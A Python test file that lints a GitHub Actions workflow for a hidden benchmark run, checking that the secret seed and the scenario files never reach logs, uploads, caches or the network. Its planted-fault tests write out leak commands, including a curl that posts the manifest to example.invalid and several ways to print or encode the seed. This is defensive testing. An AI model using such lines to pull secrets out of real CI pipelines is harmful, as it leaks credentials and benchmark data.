"""G3 hidden layer (A2329, A2331, A2332; REQ-TST-013, INV-22): what .github/workflows/g3-hidden.yml can and cannot do, read from the PARSED file, and a log scan over what its commands print.

The checks that matter for a hidden run: the workflow uploads nothing but the totals file; the seed never reaches a log or an argument; the repository is never written. Each check has a planted fault in this file that it must
catch (A2323), so a check that cannot fail would itself fail. SYNTHETIC; the seed below is a throwaway string.
"""
import copy
import pathlib
import re
import sys
import unittest

import yaml

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
PATH = ROOT / ".github" / "workflows" / "g3-hidden.yml"
TEXT = PATH.read_text(encoding="utf-8") if PATH.exists() else ""
DOC = yaml.safe_load(TEXT) if TEXT else {}
UPLOAD = "actions/upload-artifact@"
FAKE_SEED = "THROWAWAY-TEST-SEED-0123456789abcdef-A"


def steps(doc: dict) -> list[dict]:
    return doc["jobs"]["hidden"]["steps"]


def uploads(doc: dict) -> list[dict]:
    return [s for s in steps(doc) if str(s.get("uses", "")).startswith(UPLOAD)]


def upload_problems(doc: dict) -> list[str]:
    """Every way the workflow could upload more than the totals file."""
    found = []
    ups = uploads(doc)
    if len(ups) != 1:
        found.append(f"{len(ups)} upload steps")
    for s in ups:
        path = str(s.get("with", {}).get("path", "")).strip()
        if path != "${{ runner.temp }}/hidden-totals/hidden-totals.json":
            found.append("an upload names something other than the totals file")
        if any(k in s.get("with", {}) for k in ("include-hidden-files",)):
            found.append("hidden files are included")
    for s in steps(doc):
        run = str(s.get("run", ""))
        if "upload" in run.lower() and "uses" not in s:
            found.append("a run step uploads by hand")
    return found


def log_problems(doc: dict) -> list[str]:
    """Every way a step could put the seed or a scenario in the log or an argument."""
    found = []
    for s in steps(doc):
        run = str(s.get("run", ""))
        if re.search(r"(?m)^\s*set\s+-\S*x", run) or "xtrace" in run:
            found.append("a step traces its commands")
        if re.search(r"echo[^\n]*\$\{?(NOEMA_HIDDEN_SEED|SUITE_DIR)", run.replace('"::add-mask::$NOEMA_HIDDEN_SEED"', "")):
            found.append("a step echoes the seed or the scenario directory")
        if re.search(r"\b(cat|ls|head|tail|find|tee)\b[^\n]*(SUITE_DIR|hidden-suite)", run):
            found.append("a step reads the scenarios to the log")
        if "secrets." in run:
            found.append("a secret is spliced into a shell script")
        if re.search(r"--seed\b", run):
            found.append("the seed is passed as an argument")
    if "ACTIONS_STEP_DEBUG" in TEXT_OF(doc):
        found.append("debug logging is switched on")
    return found


def TEXT_OF(doc: dict) -> str:
    return yaml.safe_dump(doc)


# The allow-list (SR2 on noema#1941, finding 2). A deny-list names the leaks its author thought of; a hidden run needs the reverse: every step is pinned to the text that was read and reviewed, and anything else is refused.
# Changing a step of g3-hidden.yml means changing its hash here in the same pull request, so the change is read on purpose (the file is Tier 1: `.github/`).
PINNED_RUN_SHA256 = {
    "Mask the seed and check its fingerprint against status/G3.md": "b47338b883e7bd43bafd45082bab2bc8b88719a8c96d87c34f64f29de5771dea",
    "Directories under the runner's temp directory (the runner context is not available in a job-level env)": "6c5af89970cedc3df642fc23d50548f3a365957fb9808ec3449de258e1cb76d6",
    "Generate the scenarios inside the run (never uploaded) and check them against the spec": "0d0650d6f270caceec78a66cae1b7701165eb4b021666eadb4368950b29cac69",
    "Canary (a build with its protections off, test profile only)": "c8dcc38eda2de1c6999836c27e46f818f277abc77d3e4682a08aa7539934f12c",
    "Write the totals (only integers, booleans and fixed words)": "83ba21d7089fbda9197260e0599baf959b51d148f457fbf8162bf16ec7ab1130",
    "Verdict (the totals are validated; a run without a canary that failed clearly does not count)": "fd04d9695e5c87de8b4ef5e776ea6f23d69cc1accddad9b89268b3360b972a74",
    "Result (only a run that counts passes)": "a99a93da20cd3ee68d5a7dc26ac3108afda9ea938ad89903f1da035ce437dff2",
}
ALLOWED_USES = ("actions/checkout@", "actions/setup-python@", "actions/upload-artifact@")
SEED_STEPS = {  # the only steps that hold the secret, each with the one env key it may have
    "Mask the seed and check its fingerprint against status/G3.md": {"NOEMA_HIDDEN_SEED"},
    "Generate the scenarios inside the run (never uploaded) and check them against the spec": {"NOEMA_HIDDEN_SEED"},
    "Write the totals (only integers, booleans and fixed words)": {"NOEMA_HIDDEN_SEED"},
}
ALLOWED_STEP_ENV = {**SEED_STEPS, "Result (only a run that counts passes)": {"CODE"}}
ALLOWED_JOB_KEYS = {"if", "runs-on", "environment", "timeout-minutes", "env", "steps"}
ALLOWED_TOP_KEYS = {"name", True, "permissions", "concurrency", "jobs"}
STEP_KEYS = {"name", "id", "if", "uses", "with", "run", "env"}
JOB_IF = "github.ref == 'refs/heads/main'"  # the job runs only from the default branch (A2329); pinned by value, not only its presence (SR2 on noema#1941)
STEP_IF = {  # the one condition each step may carry; every other step has none (a missing name here means no `if`)
    "Result (only a run that counts passes)": None,
    "Upload the totals, and nothing else": "steps.verdict.outputs.code == '0' || steps.verdict.outputs.code == '1' || steps.verdict.outputs.code == '3'",
}


def allow_list_problems(doc: dict) -> list[str]:
    """Everything that is not exactly what was reviewed: the top-level and job keys, the job env, each step's text, its env and its action."""
    import hashlib

    found = []
    if set(doc) - ALLOWED_TOP_KEYS or "env" in doc:
        found.append("a top-level key that was not reviewed")
    job = doc["jobs"]["hidden"]
    if set(job) - ALLOWED_JOB_KEYS or job.get("env") != {"KIND": "${{ inputs.kind }}"}:
        found.append("the job has a key or an env that was not reviewed")
    if job.get("if") != JOB_IF:
        found.append("the job condition is not the one that was reviewed")
    for s in job["steps"]:
        name = s.get("name", "")
        if s.get("if") != STEP_IF.get(name):
            found.append(f"step {name!r} has a condition that was not reviewed")
        if set(s) - STEP_KEYS:
            found.append(f"step {name!r} has a key that was not reviewed")
        if "uses" in s:
            if not str(s["uses"]).startswith(ALLOWED_USES):
                found.append(f"step uses an action that was not reviewed: {str(s['uses']).split('@')[0]}")
            if set(s.get("env", {})):
                found.append("an action step has an env")
            continue
        digest = hashlib.sha256(str(s.get("run", "")).encode()).hexdigest()
        if PINNED_RUN_SHA256.get(name) != digest:
            found.append(f"the run text of step {name!r} is not the text that was reviewed")
        if set(s.get("env", {})) != ALLOWED_STEP_ENV.get(name, set()):
            found.append(f"step {name!r} has an env that was not reviewed")
        if any("secrets." in str(v) for k, v in s.get("env", {}).items() if k != "NOEMA_HIDDEN_SEED") or ("secrets." in str(s.get("env", {})) and name not in SEED_STEPS):
            found.append(f"step {name!r} holds a secret it should not")
    if sum(1 for s in job["steps"] if "uses" in s and str(s["uses"]).startswith("actions/upload-artifact@")) != 1:
        found.append("not exactly one upload step")
    return found


def workflow_problems(doc: dict) -> list[str]:
    """Everything the lint refuses about a workflow document: the allow-list first, and the readable deny-list checks after it (they say why)."""
    return allow_list_problems(doc) + upload_problems(doc) + log_problems(doc)


class G3HiddenWorkflow(unittest.TestCase):
    def test_it_is_dispatched_by_hand_only_in_the_protected_environment(self) -> None:
        self.assertTrue(TEXT, "no g3-hidden.yml")
        self.assertEqual(set(DOC[True]), {"workflow_dispatch"})
        self.assertEqual(DOC["jobs"]["hidden"]["environment"], "g3-hidden")
        self.assertEqual(DOC["permissions"], {"contents": "read"})
        self.assertEqual(set(DOC["jobs"]), {"hidden"})

    def test_the_only_secret_is_the_seed_and_it_is_read_only_through_the_environment_of_a_step(self) -> None:
        self.assertEqual(set(re.findall(r"secrets\.([A-Za-z0-9_]+)", TEXT)), {"G3_HIDDEN_SEED"})
        for s in steps(DOC):
            if "secrets." in yaml.safe_dump(s):
                self.assertEqual(set(s.get("env", {})) & {"NOEMA_HIDDEN_SEED"}, {"NOEMA_HIDDEN_SEED"})
                self.assertNotIn("secrets.", str(s.get("run", "")))
                self.assertNotIn("secrets.", str(s.get("with", "")))
        self.assertNotIn("vars.", TEXT)
        self.assertNotIn("github.token", TEXT)

    def test_the_inputs_are_one_choice_and_every_expression_is_known(self) -> None:
        self.assertEqual(set(DOC[True]["workflow_dispatch"]["inputs"]), {"kind"})
        self.assertEqual(DOC[True]["workflow_dispatch"]["inputs"]["kind"]["options"], ["practice", "final"])
        allowed = re.compile(r"^(inputs\.kind|secrets\.G3_HIDDEN_SEED|runner\.temp|github\.run_id|steps\.(canary|verdict)\.outputs\.code)$")
        for expr in re.findall(r"\$\{\{\s*(.*?)\s*\}\}", TEXT):
            self.assertRegex(expr, allowed)

    def test_it_uploads_nothing_but_the_totals_file(self) -> None:
        self.assertEqual(upload_problems(DOC), [])

    def test_a_planted_upload_of_a_scenario_file_is_caught(self) -> None:  # A2323
        for mutate in (
            lambda d: uploads(d)[0]["with"].update(path="${{ runner.temp }}/hidden-suite"),
            lambda d: uploads(d)[0]["with"].update(path="${{ runner.temp }}/hidden-totals/hidden-totals.json\n${{ runner.temp }}/hidden-suite/manifest.json"),
            lambda d: steps(d).append({"uses": "actions/upload-artifact@x", "with": {"path": "benchmark/out"}}),
            lambda d: steps(d).append({"run": "gh run upload scenario.json"}),
            lambda d: uploads(d)[0]["with"].update({"include-hidden-files": True}),
        ):
            doc = copy.deepcopy(DOC)
            mutate(doc)
            self.assertNotEqual(upload_problems(doc), [])

    def test_the_seed_never_reaches_a_log_or_an_argument(self) -> None:
        self.assertEqual(log_problems(DOC), [])
        self.assertNotIn("ACTIONS_STEP_DEBUG", TEXT)

    def test_a_planted_echo_or_trace_of_the_seed_is_caught(self) -> None:  # A2323
        for mutate in (
            lambda d: steps(d)[2].update(run="set -eu\necho $NOEMA_HIDDEN_SEED\n"),
            lambda d: steps(d)[2].update(run="set -x\npython -m benchmark.hidden generate"),
            lambda d: steps(d)[2].update(run='python -m benchmark.hidden generate --seed "$NOEMA_HIDDEN_SEED"'),
            lambda d: steps(d)[2].update(run='ls "$SUITE_DIR"'),
            lambda d: steps(d)[2].update(run="python x ${{ secrets.G3_HIDDEN_SEED }}"),
        ):
            doc = copy.deepcopy(DOC)
            mutate(doc)
            self.assertNotEqual(log_problems(doc), [])

    def test_the_seed_is_masked_before_use_and_every_seed_step_checks_in_order(self) -> None:
        order = [s.get("name") for s in steps(DOC)]
        self.assertLess(order.index("Mask the seed and check its fingerprint against status/G3.md"), order.index("Generate the scenarios inside the run (never uploaded) and check them against the spec"))
        for s in steps(DOC):
            if "NOEMA_HIDDEN_SEED" in s.get("env", {}):
                self.assertIn('echo "::add-mask::$NOEMA_HIDDEN_SEED"', s["run"])
        self.assertIn("fingerprint --kind", steps(DOC)[2]["run"])

    def test_the_scenarios_are_made_outside_the_workspace_and_the_job_fails_unless_the_run_counts(self) -> None:
        # The runner context is not available in a job-level env, so the directory is set by a step, still under the runner's temp directory (outside the workspace).
        self.assertNotIn("SUITE_DIR", DOC["jobs"]["hidden"].get("env", {}))
        paths = [s for s in steps(DOC) if 'SUITE_DIR=$RUNNER_TEMP/hidden-suite" >> "$GITHUB_ENV"' in str(s.get("run", ""))]
        self.assertEqual(len(paths), 1)
        last = steps(DOC)[-1]
        self.assertIn("exit 1", last["run"])
        self.assertEqual(last["env"]["CODE"], "${{ steps.verdict.outputs.code }}")

    def test_only_a_run_from_the_default_branch_may_start_and_a_planted_other_ref_is_caught(self) -> None:  # A2329, A2323
        # A dispatch can name any branch, and the job runs that branch's code with the seed in its environment: the job itself must refuse every ref but main, before the environment's approval is even asked.
        def problems(doc: dict) -> list[str]:
            gate = str(doc["jobs"]["hidden"].get("if", "")).replace(" ", "")
            return [] if gate in ("github.ref=='refs/heads/main'", "${{github.ref=='refs/heads/main'}}") else ["the job does not refuse a ref other than main"]

        self.assertEqual(problems(DOC), [])
        for planted in (None, "github.ref != 'refs/heads/main'", "github.ref == 'refs/heads/feature'", "always()", "github.ref_name == 'main' || true"):
            doc = copy.deepcopy(DOC)
            doc["jobs"]["hidden"].pop("if", None)
            if planted:
                doc["jobs"]["hidden"]["if"] = planted
            self.assertNotEqual(problems(doc), [])

    def test_actions_are_pinned_and_checkout_keeps_no_credentials(self) -> None:
        for s in steps(DOC):
            if "uses" in s:
                self.assertRegex(s["uses"], r"@[0-9a-f]{40}$")
        self.assertIs(steps(DOC)[0]["with"]["persist-credentials"], False)

    def test_no_harness_setting_or_stack_is_named(self) -> None:  # A362, A875, A1233 (the bench pack's name is kept out of .github by packs/tests, A964)
        self.assertNotRegex(TEXT, r"(?i)NOEMA_BENCH_[A-Z_]*=|docker compose|--profile")


SHA = "0" * 40


class TheLintRefusesWhatItWasNotWrittenFor(unittest.TestCase):  # A2323, SR2 on noema#1941 (finding 2): three leaks a deny-list let through, and more
    """The real workflow passes; each planted change below leaves the seed or a scenario somewhere a log, a summary, a cache or a network can read it, and the lint must refuse it."""

    def planted(self, mutate: object) -> dict:
        doc = copy.deepcopy(DOC)
        mutate(doc)  # type: ignore[operator]
        return doc

    def test_the_real_workflow_has_no_problem(self) -> None:
        self.assertEqual(workflow_problems(DOC), [])

    def test_a_spaced_out_seed_printed_by_a_pipe_is_refused(self) -> None:
        doc = self.planted(lambda d: steps(d)[4].update(run=steps(d)[4]["run"] + '\nprintf "%s" "$NOEMA_HIDDEN_SEED" | sed "s/./& /g"\n'))
        self.assertNotEqual(workflow_problems(doc), [])

    def test_a_cache_save_of_the_scenario_folder_is_refused(self) -> None:
        doc = self.planted(lambda d: steps(d).append({"uses": f"actions/cache/save@{SHA}", "with": {"path": "hidden-suite", "key": "k"}}))
        self.assertNotEqual(workflow_problems(doc), [])

    def test_a_scenario_file_written_to_the_job_summary_is_refused(self) -> None:
        doc = self.planted(lambda d: steps(d)[4].update(run=steps(d)[4]["run"] + '\npython -m json.tool "$SUITE_DIR/manifest.json" >> "$GITHUB_STEP_SUMMARY"\n'))
        self.assertNotEqual(workflow_problems(doc), [])

    def test_a_step_if_that_was_not_reviewed_is_refused(self) -> None:  # SR2 on noema#1941 (non-blocking finding), A2323: a step that never runs, or runs on its own terms, makes a run that does not count pass
        for name in ("Result (only a run that counts passes)", "Verdict (the totals are validated; a run without a canary that failed clearly does not count)", "Canary (a build with its protections off, test profile only)"):
            for value in ("false", "always()", "success() || failure()"):
                with self.subTest(step=name, value=value):
                    doc = self.planted(lambda d, n=name, v=value: next(x for x in steps(d) if x.get("name") == n).update({"if": v}))
                    self.assertNotEqual(workflow_problems(doc), [])

    def test_a_job_if_that_was_not_reviewed_is_refused(self) -> None:  # SR2 on noema#1941: the job's own condition is data too
        for value in ("true", "github.ref != 'refs/heads/main'", "github.ref == 'refs/heads/main' || true"):
            with self.subTest(value=value):
                doc = self.planted(lambda d, v=value: d["jobs"]["hidden"].update({"if": v}))
                self.assertNotEqual(workflow_problems(doc), [])

    def test_other_ways_out_are_refused(self) -> None:
        for mutate in (
            lambda d: steps(d).append({"run": 'curl -s -d @"$SUITE_DIR/manifest.json" https://example.invalid'}),
            lambda d: steps(d)[4].update(run=steps(d)[4]["run"] + '\nbase64 "$NOEMA_HIDDEN_SEED"\n'),
            lambda d: steps(d)[4].update(run=steps(d)[4]["run"] + '\necho "x=$(cat $SUITE_DIR/manifest.json)" >> "$GITHUB_OUTPUT"\n'),
            lambda d: d["jobs"]["hidden"]["env"].update(EXTRA="${{ secrets.G3_HIDDEN_SEED }}"),
            lambda d: steps(d)[3].update(env={"NOEMA_HIDDEN_SEED": "${{ secrets.G3_HIDDEN_SEED }}"}),
            lambda d: steps(d).append({"uses": f"actions/upload-artifact@{SHA}", "with": {"path": "x"}}),
            lambda d: d.update(env={"A": "b"}),
        ):
            with self.subTest(mutate=mutate):
                self.assertNotEqual(workflow_problems(self.planted(mutate)), [])


class LogScan(unittest.TestCase):
    """What the commands print is fixed words only: run them on the throwaway seed and scan the output (the seed, its integer, its fingerprint, a case id)."""

    def test_the_command_output_holds_no_seed_fingerprint_or_case_id(self) -> None:
        import contextlib
        import io
        import os
        import tempfile

        from benchmark.hidden import __main__ as cli, seeds

        needles = [FAKE_SEED, str(seeds.derive(FAKE_SEED)), seeds.fingerprint(FAKE_SEED)]
        with tempfile.TemporaryDirectory() as tmp:
            ledger = pathlib.Path(tmp) / "G3.md"
            ledger.write_text(f"fingerprint final {seeds.fingerprint(FAKE_SEED)} status: unused\n", encoding="utf-8")
            os.environ["NOEMA_HIDDEN_SEED"] = FAKE_SEED
            try:
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
                    cli.main(["fingerprint", "--kind", "final", "--ledger", str(ledger)])
                    cli.main(["generate", "--out", str(pathlib.Path(tmp) / "suite")])
                    cli.main(["totals", "--kind", "final", "--out", str(pathlib.Path(tmp) / "t.json")])
                    cli.main(["verdict", "--totals", str(pathlib.Path(tmp) / "t.json")])
                    cli.main(["canary-run"])
            finally:
                os.environ.pop("NOEMA_HIDDEN_SEED", None)
        text = buf.getvalue()
        self.assertTrue(text.strip())
        self.assertFalse(any(n in text for n in needles))
        self.assertIsNone(re.search(r"BEN-[A-Z]+-\d{4}", text))
        # the scan itself can fail: a planted echo is found
        planted = text + "\nseed=" + FAKE_SEED
        self.assertTrue(any(n in planted for n in needles))


if __name__ == "__main__":
    unittest.main()
